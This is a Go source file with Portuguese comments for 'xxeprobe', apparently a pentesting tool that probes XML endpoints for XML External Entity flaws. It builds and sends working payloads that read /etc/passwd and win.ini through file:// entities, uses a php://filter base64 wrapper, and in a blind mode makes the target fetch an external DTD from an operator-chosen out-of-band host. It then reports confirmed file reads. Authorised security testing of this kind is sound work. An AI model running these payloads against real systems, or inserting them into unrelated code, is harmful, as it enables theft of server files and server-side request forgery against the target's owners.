// xxeprobe — XML External Entity genérico. Prova in-band pela assinatura do
// arquivo lido (ex. root:...:0:0: do /etc/passwd), nunca por "deu erro". Suporta
// template do usuário (marcador &XXE;) e modo cego via OOB (-oob). Nunca envia
// billion laughs / expansão de entidade (DoS) — isso é destrutivo.
package main

import (
	"bytes"
	"context"
	"crypto/tls"
	"encoding/base64"
	"flag"
	"fmt"
	"io"
	"net/http"
	"net/url"
	"os"
	"regexp"
	"strings"
	"time"
)

const (
	toolName     = "xxeprobe"
	agentePadrao = "xxeprobe"
)

// houveResposta: ao menos uma requisição obteve resposta (distingue "testado e
// limpo" de "alvo inalcançável" no evento end).
var houveResposta bool

// reBase64 captura blobs base64 na resposta (payload php-filter devolve o arquivo
// codificado — sem decodificar, a assinatura nunca casaria = falso-negativo).
var reBase64 = regexp.MustCompile(`[A-Za-z0-9+/]{24,}={0,2}`)

type listaFlag []string

func (l *listaFlag) String() string { return strings.Join(*l, ", ") }
func (l *listaFlag) Set(v string) error {
	if v = strings.TrimSpace(v); v != "" {
		*l = append(*l, v)
	}
	return nil
}

type opcoes struct {
	url      string
	metodo   string
	ctype    string
	data     string
	field    string
	arquivo  string
	oob      string
	headers  listaFlag
	cookie   string
	ua       string
	timeout  time.Duration
	insecure bool
}

func uso() {
	fmt.Fprint(os.Stderr, `xxeprobe — XML External Entity (prova pela assinatura do arquivo)

MÉTODO
  In-band: injeta DOCTYPE com entidade externa (file://) e confirma SÓ quando a
  assinatura do arquivo aparece na resposta (/etc/passwd: root:...:0:0: ;
  win.ini: [fonts]/[extensions]). Se -data trouxer um template XML, a entidade
  &XXE; é injetada no lugar do marcador &XXE; ; senão tenta envelopes genéricos
  (funciona em endpoints que ecoam o XML). Cego: com -oob dispara busca externa
  e avisa para conferir o colaborador. Nunca manda expansão de entidade (DoS).

USO
  xxeprobe -u https://alvo/api/xml
  xxeprobe -u https://alvo/import -data '<pedido><nome>&XXE;</nome></pedido>'
  xxeprobe -u https://alvo/import -field manifest -data '<manifest><device>&XXE;</device></manifest>'
  xxeprobe -u https://alvo/api -arquivo /etc/passwd -json
  xxeprobe -u https://alvo/api -oob http://SEU-OOB/xxe

OPÇÕES
  -u         endpoint que recebe XML
  -m         método (padrão POST)
  -ct        Content-Type (padrão application/xml; vira urlencoded com -field)
  -data      template XML com marcador &XXE; (opcional)
  -field     envia o payload neste campo de formulário (urlencoded) em vez de corpo cru
  -arquivo   arquivo a ler (padrão: /etc/passwd e c:\windows\win.ini)
  -oob       URL do colaborador p/ XXE cego (http://host/path)
  -H         header extra, repetível
  -cookie    atalho para header Cookie
  -ua        User-Agent (padrão xxeprobe)
  -timeout   timeout por requisição (padrão 15s)
  -k         não valida certificado TLS
  -json      NDJSON em stdout (ver ../EVENTOS.md)
`)
}

type alvoArquivo struct {
	caminho string
	re      *regexp.Regexp
	rotulo  string
}

func main() {
	var o opcoes
	flag.Usage = uso
	flag.StringVar(&o.url, "u", "", "endpoint que recebe XML")
	flag.StringVar(&o.metodo, "m", "POST", "método HTTP")
	flag.StringVar(&o.ctype, "ct", "application/xml", "Content-Type")
	flag.StringVar(&o.data, "data", "", "template XML com marcador &XXE;")
	flag.StringVar(&o.field, "field", "", "envia o payload neste campo de formulário (urlencoded) em vez de corpo XML cru")
	flag.StringVar(&o.arquivo, "arquivo", "", "arquivo a ler")
	flag.StringVar(&o.oob, "oob", "", "URL do colaborador p/ XXE cego")
	flag.Var(&o.headers, "H", "header extra (repetível)")
	flag.StringVar(&o.cookie, "cookie", "", "atalho para header Cookie")
	flag.StringVar(&o.ua, "ua", agentePadrao, "User-Agent")
	flag.DurationVar(&o.timeout, "timeout", 15*time.Second, "timeout por requisição")
	flag.BoolVar(&o.insecure, "k", false, "não validar certificado TLS")
	jsonFlag := flag.Bool("json", false, "saída NDJSON")
	flag.Parse()
	setupJSON(*jsonFlag)

	if strings.TrimSpace(o.url) == "" {
		uso()
		os.Exit(2)
	}
	if strings.TrimSpace(o.data) != "" && !strings.Contains(o.data, "&XXE;") {
		msg("-data fornecido sem o marcador &XXE;; ele será ignorado e serão usados envelopes genéricos. Coloque &XXE; onde a entidade deve ser inserida.")
	}

	inicio := time.Now()
	emit("begin", evt{"v": 1, "argv": os.Args[1:], "start": inicio.UTC().Format(time.RFC3339), "target": o.url})

	alvos := alvosPadrao()
	if o.arquivo != "" {
		alvos = []alvoArquivo{{o.arquivo, regexp.MustCompile(regexp.QuoteMeta(filtroLinha(o.arquivo))), o.arquivo}}
	}

	cli := novoCliente(&o)
	achou := false

	// --- In-band file read ---
	for _, af := range alvos {
		if provaInBand(cli, &o, af) {
			achou = true
			break
		}
	}

	// --- Cego (OOB) ---
	if o.oob != "" {
		enviarOOB(cli, &o)
	}

	fim := evt{"ok": houveResposta, "count": jsonCount(), "dur_ms": time.Since(inicio).Milliseconds()}
	if !houveResposta {
		fim["err"] = "nenhuma resposta do alvo (inalcançável?)"
	}
	emit("end", fim)
	flushJSON()
	if !achou {
		os.Exit(1)
	}
}

func alvosPadrao() []alvoArquivo {
	return []alvoArquivo{
		{"/etc/passwd", regexp.MustCompile(`root:.*:0:0:`), "/etc/passwd (Linux)"},
		{"c:/windows/win.ini", regexp.MustCompile(`(?i)\[(fonts|extensions)\]|16-bit app support`), "win.ini (Windows)"},
	}
}

// filtroLinha dá um trecho esperado para um arquivo customizado (sem assinatura
// conhecida, usa o próprio nome como fraca âncora — o operador confirma).
func filtroLinha(arq string) string {
	t := strings.TrimRight(arq, `/\`)
	base := t
	if i := strings.LastIndexAny(t, `/\`); i >= 0 {
		base = t[i+1:]
	}
	if base == "" { // caminho só com separadores: usa o nome cru (nunca regex vazia)
		base = arq
	}
	return base
}

func provaInBand(cli *http.Client, o *opcoes, af alvoArquivo) bool {
	for _, p := range payloadsInBand(o.data, af.caminho) {
		status, body, err := enviar(cli, o, p.xml)
		if err != nil {
			msg("erro: " + err.Error())
			continue
		}
		emit("http", evt{"url": o.url, "status": status, "method": strings.ToUpper(o.metodo), "bytes": len(body)})

		// Remove a reflexão do próprio payload antes de casar: o caminho aparece no
		// file:// do DOCTYPE, então um endpoint que apenas ecoa o XML casaria com a
		// âncora (basename do arquivo) sem ter lido nada — falso-positivo. Sobra o
		// que o parser realmente expandiu (conteúdo do arquivo).
		limpo := body
		for _, frag := range []string{p.xml, url.QueryEscape(p.xml)} {
			if frag != "" {
				limpo = bytes.ReplaceAll(limpo, []byte(frag), nil)
			}
		}

		if af.re.Match(limpo) {
			relatar(o, af, p.rotulo, primeiraLinhaCasada(af.re, limpo))
			return true
		}
		// php-filter: o arquivo volta em base64 — decodifica os blobs e tenta casar
		if p.b64 {
			for _, blob := range reBase64.FindAll(limpo, -1) {
				if dec := decodeBase64(blob); dec != nil && af.re.Match(dec) {
					relatar(o, af, p.rotulo+" (base64 decodificado)", primeiraLinhaCasada(af.re, dec))
					return true
				}
			}
		}
	}
	return false
}

func relatar(o *opcoes, af alvoArquivo, rotulo, trecho string) {
	emit("finding", evt{
		"ftype": "xxe-file-read", "sev": "crit", "title": "XXE — leitura de arquivo (in-band)",
		"url":    o.url,
		"detail": fmt.Sprintf("payload %s leu %s: a resposta trouxe a assinatura do arquivo (%q). XXE confirmado — leitura arbitrária de arquivos, SSRF e possivelmente RCE (expect://).", rotulo, af.rotulo, trecho),
		"valor":  af.caminho,
	})
	if !jsonOut {
		fmt.Printf("[CRIT] XXE file-read %s via %s — %q\n", af.rotulo, rotulo, trecho)
	}
}

// decodeBase64 tenta std e raw (com/sem padding); nil se não decodifica.
func decodeBase64(blob []byte) []byte {
	s := string(blob)
	if d, err := base64.StdEncoding.DecodeString(s); err == nil {
		return d
	}
	if d, err := base64.RawStdEncoding.DecodeString(strings.TrimRight(s, "=")); err == nil {
		return d
	}
	return nil
}

type payload struct {
	rotulo string
	xml    string
	b64    bool // resposta esperada em base64 (php-filter): decodificar antes de casar
}

func payloadsInBand(template, caminho string) []payload {
	uri := "file://" + caminho
	if !strings.HasPrefix(caminho, "/") {
		uri = "file:///" + strings.TrimPrefix(caminho, "/")
	}
	doctype := fmt.Sprintf(`<!DOCTYPE r [<!ENTITY xxe SYSTEM "%s">]>`, uri)
	var out []payload
	if strings.Contains(template, "&XXE;") {
		// injeta no template do usuário: prepende DOCTYPE e troca todos os marcadores
		corpo := strings.ReplaceAll(template, "&XXE;", "&xxe;")
		corpo = garanteDoctype(corpo, doctype)
		out = append(out, payload{"template-usuário", corpo, false})
		return out
	}
	// envelopes genéricos (endpoints que ecoam o XML parseado)
	for _, raiz := range []string{"r", "root", "data", "x", "foo", "root xmlns=\"\""} {
		tag := strings.Fields(raiz)[0]
		dt := strings.Replace(doctype, "r [", tag+" [", 1)
		out = append(out, payload{"envelope <" + tag + ">", fmt.Sprintf(`<?xml version="1.0"?>%s<%s>&xxe;</%s>`, dt, tag, tag), false})
	}
	// php filter wrapper (base64, para arquivos que quebram o parser XML)
	phpuri := "php://filter/convert.base64-encode/resource=" + caminho
	dtp := fmt.Sprintf(`<!DOCTYPE r [<!ENTITY xxe SYSTEM "%s">]>`, phpuri)
	out = append(out, payload{"php-filter-base64", fmt.Sprintf(`<?xml version="1.0"?>%s<r>&xxe;</r>`, dtp), true})
	return out
}

func garanteDoctype(corpo, doctype string) string {
	corpo = strings.TrimSpace(corpo)
	if strings.HasPrefix(corpo, "<?xml") {
		if i := strings.Index(corpo, "?>"); i >= 0 {
			return corpo[:i+2] + doctype + corpo[i+2:]
		}
	}
	return `<?xml version="1.0"?>` + doctype + corpo
}

func enviarOOB(cli *http.Client, o *opcoes) {
	// parameter entity que busca um DTD externo (XXE cego clássico)
	dtd := fmt.Sprintf(`<?xml version="1.0"?><!DOCTYPE r [<!ENTITY %% ext SYSTEM "%s">%%ext;]><r>oob</r>`, o.oob)
	status, _, err := enviar(cli, o, dtd)
	if err != nil {
		msg("OOB: erro ao enviar: " + err.Error())
		return
	}
	emit("http", evt{"url": o.url, "status": status, "method": strings.ToUpper(o.metodo)})
	emit("finding", evt{
		"ftype": "xxe-oob-enviado", "sev": "info", "title": "XXE cego: sonda OOB enviada",
		"url":    o.url,
		"detail": fmt.Sprintf("payload de XXE cego apontando para %s foi enviado (status %d). Confirme no seu colaborador OOB se houve requisição de entrada — só então é XXE confirmado.", o.oob, status),
	})
	if !jsonOut {
		fmt.Printf("[info] OOB enviado para %s (status %d) — confira o colaborador\n", o.oob, status)
	}
}

func enviar(cli *http.Client, o *opcoes, corpo string) (int, []byte, error) {
	ctx, cancel := context.WithTimeout(context.Background(), o.timeout)
	defer cancel()
	ctype := o.ctype
	if o.field != "" {
		// Embrulha o payload num campo de formulário: endpoints que recebem o XML
		// como um parâmetro POST (ex.: manifest=<xml>), não como corpo cru.
		corpo = url.Values{o.field: {corpo}}.Encode()
		if ctype == "application/xml" { // só troca o default; respeita -ct explícito
			ctype = "application/x-www-form-urlencoded"
		}
	}
	req, err := http.NewRequestWithContext(ctx, strings.ToUpper(o.metodo), o.url, strings.NewReader(corpo))
	if err != nil {
		return 0, nil, err
	}
	req.Header.Set("User-Agent", o.ua)
	req.Header.Set("Content-Type", ctype)
	if o.cookie != "" {
		req.Header.Set("Cookie", o.cookie)
	}
	for _, h := range o.headers {
		if i := strings.IndexByte(h, ':'); i > 0 {
			req.Header.Set(strings.TrimSpace(h[:i]), strings.TrimSpace(h[i+1:]))
		}
	}
	resp, err := cli.Do(req)
	if err != nil {
		return 0, nil, err
	}
	defer resp.Body.Close()
	houveResposta = true
	b, _ := io.ReadAll(io.LimitReader(resp.Body, 2<<20))
	return resp.StatusCode, b, nil
}

func primeiraLinhaCasada(re *regexp.Regexp, body []byte) string {
	for _, linha := range strings.Split(string(body), "\n") {
		if re.MatchString(linha) {
			linha = strings.TrimSpace(linha)
			if len(linha) > 120 {
				linha = linha[:120] + "…"
			}
			return linha
		}
	}
	m := re.Find(body)
	return string(m)
}

func novoCliente(o *opcoes) *http.Client {
	tr := &http.Transport{TLSClientConfig: &tls.Config{InsecureSkipVerify: o.insecure}, Proxy: http.ProxyFromEnvironment}
	return &http.Client{Transport: tr, Timeout: o.timeout}
}

func msg(s string) {
	if jsonOut {
		emit("log", evt{"msg": s})
	} else {
		fmt.Fprintln(os.Stderr, s)
	}
}
